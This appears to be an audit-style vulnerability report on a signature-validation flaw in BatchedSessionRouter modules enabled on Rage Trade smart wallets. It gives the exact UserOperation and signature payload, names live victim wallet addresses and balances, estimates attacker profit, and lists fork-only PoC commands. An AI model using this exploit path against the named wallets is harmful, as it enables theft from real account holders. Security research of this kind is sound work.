# Rage Trade — BatchedSessionRouter empty-sessionData arbitrary execution on Rage smart wallets

**Protocol:** Rage Trade (`rage-trade`, Perps Aggregator, `aggregators` track)
**Chains:** Optimism (main exploitable residual value) + Arbitrum (Rage-deployed BatchedSessionRouter and Biconomy old BatchedSessionRouter)
**Status:** EXTRACTABLE (positive-net residual dust on dormant Rage smart wallets; confidence LOW because value is small/dust-level)
**Pinned state:** Optimism block **161408148** (`0xc6cd929ccbab13dba3e2d263875ec8d65f60dd63d506d78aa2b6c1c1856947e7`, timestamp 1798415073); Arbitrum block **537277305** (`0x0e73d498a7f7854fa1a9aff5b9022523d371c5d6706f93746caa57a29331b155`, timestamp 1798414049).

## Addresses

### Vulnerable session modules
- **Rage-deployed BatchedSessionRouter (Rage BSR):** `0x9dE1e01dC0f041FF1bB3F01a0a21BCB7459fFdC5` — Arbitrum & Optimism, code size 3,810 bytes; created by Rage v2 deployer `0xC2AeC670cEF6031cCE74CBeAe9175D4213348f93` in Arbitrum tx `0x0516149c0c8154411c010afd23e777bd364ef1ce5972683ff99149463d4ccb48` / block 130,117,034 (see `work/rage-trade/evidence/lineage_arb_op.json`); verified source `BatchedSessionRouter` in `work/rage-trade/evidence/RageBatchedSessionRouter_etherscan.json`.
- **Old Biconomy BatchedSessionRouter used by Rage smart-wallet sessions:** `0x000008dA71757C0E1D83CE56c823E25Aa49bC058` — same vulnerable code family on Arbitrum & Optimism; 52 enabled accounts on Arbitrum and 47 on Optimism; 45/52 and 40/47 respectively are in Rage's 1,273-address smart-wallet set derived from Rage events (`work/rage-trade/evidence`).
- **Patched BSR (control, rejects):** `0x00000D09967410f8C76752A104c9848b57ebba55`.
- **EntryPoint v0.6:** `0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789`; **Biconomy SmartAccount implementation:** `0x0000002512019Dafb59528B82CB92D3c5D2423aC`; **SmartAccountFactory v2:** `0x000000a56Aaca3e9a4C479ea6b6CD0DbcB6634F5`.

### Affected value-bearing Rage smart wallets at pinned Optimism block
All are Biconomy SmartAccount V2 accounts with the vulnerable old BSR enabled (`isModuleEnabled(0x000008dA...) == true` at block 161408148). Three are in Rage's smart-wallet set (`/tmp/rage_smartwallets_full.json` / `work/rage-trade/evidence`), the last two are additional old-BSR accounts with the same module:
- `0x47021b60e0fc9ed371d0e2eb531501c3a4458491` (Rage smart wallet): LARRY `1,000,000,000,000,000,000,000,000,000` raw (1,000,000,000 LARRY, 18d) + WGC `1,000,000` raw (1.0 WGC, 6d); ETH 0; EP deposit 0.
- `0xf5433b068a87141c5e214931288942b2ceb212b0` (Rage smart wallet): LARRY `1e27` raw + WGC `1,000,000` raw; ETH 0; EP deposit 0.
- `0x6730d6e14be44b169f5432454f10089522280f91` (Rage smart wallet): LARRY `1e27` raw; ETH 0; EP deposit 0.
- `0xe4718282022518a2499dd73fc767654095f198a5` (old-BSR account not in Rage event set): LARRY `1e27` raw (plus OX dust on Arbitrum).
- `0xfc8dee0e29a9a4bb39af7029c0b30dfe4cfd84a4` (old-BSR account not in Rage event set): LARRY `1e27` raw (plus OX dust on Arbitrum).
- **Rage BSR account with residual value:** `0x53ede8649c8bc7b1c702c97cd42869d84ee009b5` (in Rage smart-wallet set; Rage BSR enabled on Arb+OP): OP USDT `99` raw (0.000099 USDT, 6d), ETH `1` wei, EntryPoint deposit `296,937` wei; Arb EP deposit `305,893` wei. Rage BSR second account `0x6d95498f3103b9913edb4752fb1147e021cefa94` is empty.

**Enumeration:** Biconomy SmartAccountFactory v2 `AccountCreation`/`AccountCreationWithoutIndex` logs yield **78,602** unique accounts on Arbitrum (Multicall3 `isModuleEnabled` scan) and **19,703** on Optimism (Blockscout 198 pages, `work/rage-trade/evidence/op_scan.json`): Arbitrum hits = 2 Rage BSR + 52 old BSR = 54; Optimism hits = 2 Rage BSR + 47 old BSR = 49. All 54/49 accounts were scanned for ETH, EntryPoint deposits and token balances (`evidence/bsr_accounts_state_final.json`, `evidence/bsr_value_map.json`). The only liquid value is the five LARRY accounts above + 99 raw USDT on Rage BSR account `0x53ede...`; WGC/ DTORO/ OPT have no DEX pair, and Arbitrum OX/FTW dust ($0.0017 gross across 30 accounts) is uneconomical after Arbitrum gas.

## Bug

`BatchedSessionRouter.validateUserOp(UserOperation calldata userOp, bytes32 userOpHash)` decodes:

```solidity
(bytes memory moduleSignature, ) = abi.decode(userOp.signature, (bytes, address));
(address sessionKeyManager, SessionData[] memory sessionData, bytes memory sessionKeySignature)
    = abi.decode(moduleSignature, (address, SessionData[], bytes));
address recovered = ECDSA.recover(
    ECDSA.toEthSignedMessageHash(keccak256(abi.encodePacked(userOpHash, sessionKeyManager))),
    sessionKeySignature
);
(address[] memory destinations, uint256[] memory callValues, bytes[] memory operationCalldatas)
    = abi.decode(userOp.callData[4:], (address[], uint256[], bytes[])); // executeBatch selector 0x47e1da2a
uint256 length = sessionData.length;
for (uint i; i < length; ) {
    ISessionKeyManager(sessionKeyManager).validateSessionKey(...);
    address sessionKey = ISessionValidationModule(sessionData[i].sessionValidationModule)
        .validateSessionParams(destinations[i], callValues[i], operationCalldatas[i], ...);
    if (recovered != sessionKey) return SIG_VALIDATION_FAILED;
    ...
    ++i;
}
return _packValidationData(false, earliestValidUntil, latestValidAfter);
```

There is **no** `require(sessionData.length == destinations.length)`, **no** `require(sessionData.length > 0)`, and **no** `require(IModuleManager(userOp.sender).isModuleEnabled(sessionKeyManager))`. When `sessionData` is the empty array, the loop body executes zero times and the function returns `_packValidationData(false, type(uint48).max, 0)` — validation success — regardless of `sessionKeySignature`, `destinations`, `callValues`, or `operationCalldatas`. Because the vulnerable BSR is enabled on the SmartAccount, the SmartAccount routes `validateUserOp` to it and EntryPoint then executes the attacker's `executeBatch(...)` call from the smart account. The patched module `0x00000D09...` adds the module-enabled check and `Lengths mismatch` check and rejects the same UserOp (control test PASS).

## Path

1. Attacker builds a `UserOperation` with `sender = victim smart account`, `nonce = EntryPoint.getNonce(victim, 0)`, `callData = executeBatch(address[] dest, uint256[] value, bytes[] data)`, `maxFeePerGas = 0`, `maxPriorityFeePerGas = 0`.
2. `userOp.signature = abi.encode(abi.encode(address(0), new SessionData[](0), valid65ByteSig), vulnerableBSR)`.
   The dummy signature is a valid ECDSA signature over any digest (e.g., signed by a throwaway key for `keccak("\x19Ethereum Signed Message:\n32", keccak256(abi.encodePacked(userOpHash, address(0))))`); no session-key authorization is required because the loop is skipped.
3. `destinations` = token contracts and attacker; `data` = `IERC20.transfer(attacker, victimBalance)` for each token, and optionally native value transfer for ETH. One batch can drain arbitrary tokens + ETH from the smart account.
4. Attacker calls `EntryPoint.handleOps([op], payable(attacker))`. SmartAccount `validateUserOp` recognizes BSR as an enabled module, calls BSR, gets a valid validation result, executes the batch via the SmartAccount, and tokens move to attacker. No admin/insider key, no victim signature, no allowance, no flashloan, no capital lockup.

## Before/after state (pinned block 161408148, Optimism; fork-verified)

| Victim (Rage smart wallet) | Module | Before | After (PoC run) |
|---|---|---|---|
| `0x47021b60...4458491` | old BSR `0x000008dA...` | LARRY `1e27` raw (=1e9 LARRY), WGC `1,000,000` raw, ETH 0 | LARRY 0, WGC 0 → attacker receives both (fork PASS) |
| `0xf5433b06...212b0` | old BSR `0x000008dA...` | LARRY `1e27` raw, WGC `1,000,000` raw, ETH 0 | LARRY 0, WGC 0 → attacker receives both (fork PASS) |
| `0x6730d6e1...22280f91` | old BSR `0x000008dA...` | LARRY `1e27` raw, ETH 0 | LARRY 0 → attacker receives (fork PASS) |
| `0x53ede864...e009b5` | Rage BSR `0x9dE1...` | USDT `99` raw, ETH `1` wei, EP deposit `296,937` wei | USDT 0, ETH 0 (fork PASS; EP deposit claimable via `withdrawTo` call in same batch) |

Additional old-BSR accounts with the same LARRY balance (not in Rage event set): `0xe4718282...f198a5`, `0xfc8dee0e...f84a4` — same path drains each `1e27` raw LARRY.

## Economics

- LARRY price from Dexscreener Uniswap V3 Optimism pair `0x3D0159b767F4C8BDA37118c27F79582ca272E470` (LARRY/WETH, liquidity.usd ≈ $959.06): **$4.815e-12 per LARRY**; 1e9 LARRY = **$0.004815** per account.
- Rage-indexed OP value: 3 LARRY accounts × $0.004815 = **$0.014445**; plus 99 raw USDT = 0.000099 × 0.999523 = **$0.000099**; Rage-indexed gross ≈ **$0.01454**. WGC (2 accounts × 1.0 WGC) has no DEX pair/price and is treated as $0.
- Module-wide OP value including 2 non-Rage-indexed old-BSR LARRY accounts: 5 × $0.004815 = **$0.024075** + $0.000099 = **$0.02417**.
- Arbitrum OX dust on 30 accounts (5 OX each, $0.00001125/OX = $0.00169 gross) and FTW dust ($0.000039 gross) are not economically realizable: a 30-op handleOps batch costs more than $0.0017 in Arbitrum gas; excluded from net.
- Gas: Optimism effective gasPrice ≈ 12,300 wei (sample receipts), baseFee 7,567 wei; ~450k–700k L2 gas for a multi-victim `handleOps` tx ≈ $0.00001–0.00003; L1 data fee ≈ 0.0000000006 ETH range; Uniswap swap gas ≈ $0.0002; total gas/fees < **$0.001**. Net after gas/slippage (Uniswap V3 pool depth > 99 trillion LARRY; selling 5e9 LARRY is negligible impact) ≈ **$0.0135 Rage-indexed / $0.023 module-wide**. Positive net, dust-scale.

## PoC / reproduction

- `work/rage-trade/fuzz/test/RageOPExploit.t.sol`:
  - `OP_FORK_RPC=https://mainnet.optimism.io OP_PIN=161408148 VICTIM=0x47021b60e0fc9ed371d0e2eb531501c3a4458491 forge test --match-test test_drain_victim -vv` → PASS (drains LARRY+WGC via old BSR; log `work/rage-trade/evidence/op_victim_0x47021_drain.log`).
  - `VICTIM=0xf5433b068a87141c5e214931288942b2ceb212b0` → PASS (log `op_victim_0xf543_drain.log`).
  - `VICTIM=0x6730d6e14be44b169f5432454f10089522280f91` → PASS (log `op_victim_0x6730_drain.log`).
  - `VICTIM=0x53ede8649c8bc7b1c702c97cd42869d84ee009b5 MODULE=0x9dE1e01dC0f041FF1bB3F01a0a21BCB7459fFdC5` → PASS (drains 99 raw USDT via Rage's own BSR; log `op_victim_0x53ede_rageBSR_drain.log`).
- `work/rage-trade/fuzz/test/RageOldBSRExploit.t.sol` (Arbitrum fork, pin 537277305):
  - `test_direct_validate_empty_sessionData` PASS: Rage BSR returns validation aggregator `address(0)` for empty sessionData.
  - `test_control_patched_module_rejects` PASS: patched BSR `0x00000D09...` rejects.
  - `test_exploit_mechanics_model_funded` PASS: old BSR drains 1 ETH from model-funded account `0x73902e...` via EntryPoint handleOps.
  - `test_exploit_rageBSR_model_funded` PASS: Rage BSR drains 1 ETH from model-funded account `0x53ede...` (vm.deal model change only).
  - `testFuzz_rageBSR_acceptsEmptySessionData(bytes32,uint96)` PASS 1,000 runs (`evidence/fuzz_bsr.log`): deployed Rage BSR accepts empty sessionData for arbitrary `userOpHash` and destinations.
- Commands for `RageOPExploit.t.sol` above; `RageOldBSRExploit.t.sol`: `ARB_RPC=https://arb1.arbitrum.io/rpc ARB_PIN=537277305 forge test -vv`.

## Risks / limitations

- Value is dust-level ($0.0145 Rage-indexed, $0.024 module-wide); WGC/DTORO/OPTOPUS have no observable DEX market and are valued at $0. Rage BSR's own residual is only 99 raw USDT + EP dust on one OP account; the main positive value sits in Rage-indexed smart wallets using Biconomy's old BSR `0x000008dA...` (same vulnerable session-key architecture), with two additional non-Rage-indexed old-BSR accounts.
- Attacker must pay Optimism gas (negligible at current gas price) and needs to sell LARRY on the Uniswap V3 OP pool; selling 5e9 LARRY is negligible vs pool depth.
- Accounts are dormant; future deposits into any BSR-enabled smart account become immediately drainable. Users can mitigate by disabling/replacing the module (`disableModule` via account owner) or withdrawing funds; Rage is shut down and its frontend no longer routes users.
- No mainnet transactions were broadcast; all PoCs ran on forks (`OP_PIN=161408148`, `ARB_PIN=537277305`).

## Key files
- `work/rage-trade/evidence/op_scan.json`, `op_accounts.json`, `bsr_accounts_state_final.json`, `bsr_value_map.json`, `arb_bsr_hits.json`, `hits_state_pin.json`, `lineage_arb_op.json`, `RageBatchedSessionRouter_etherscan.json`, `RageBSR_op_etherscan.json`, `EthTransferVerifier*_etherscan.json`, `Splitter_etherscan.json`
- `work/rage-trade/fuzz/test/RageOPExploit.t.sol`, `RageOldBSRExploit.t.sol`
- Logs: `work/rage-trade/evidence/op_victim_*.log`, `fuzz_bsr.log`
